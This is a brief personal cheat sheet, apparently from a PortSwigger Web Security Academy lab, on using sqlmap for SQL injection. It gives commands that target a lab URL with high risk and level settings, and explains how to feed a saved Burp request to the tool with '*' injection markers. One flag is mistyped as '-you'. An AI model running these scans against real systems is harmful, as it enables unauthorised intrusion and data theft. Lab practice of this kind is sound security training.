# sqlmap0.1

```bash
sqlmap -h
```

**1.** sqlmap -you "https://0ada0040031be3ac81a7f9c200d70017.web-security-academy.net/filter?category=Toys+%26+Games"

1. Get the full request from burp(ex: login request) >> to a file in kali
2. then use **sqlmap -r <fileMade.txt>**
3. put * on cookie or somth you want sqlmap to inject

```bash
sqlmap -u "https://0ada0040031be3ac81a7f9c200d70017.web-security-academy.net/filter?category=Toys+%26+Games" --risk 3 --level 5
```
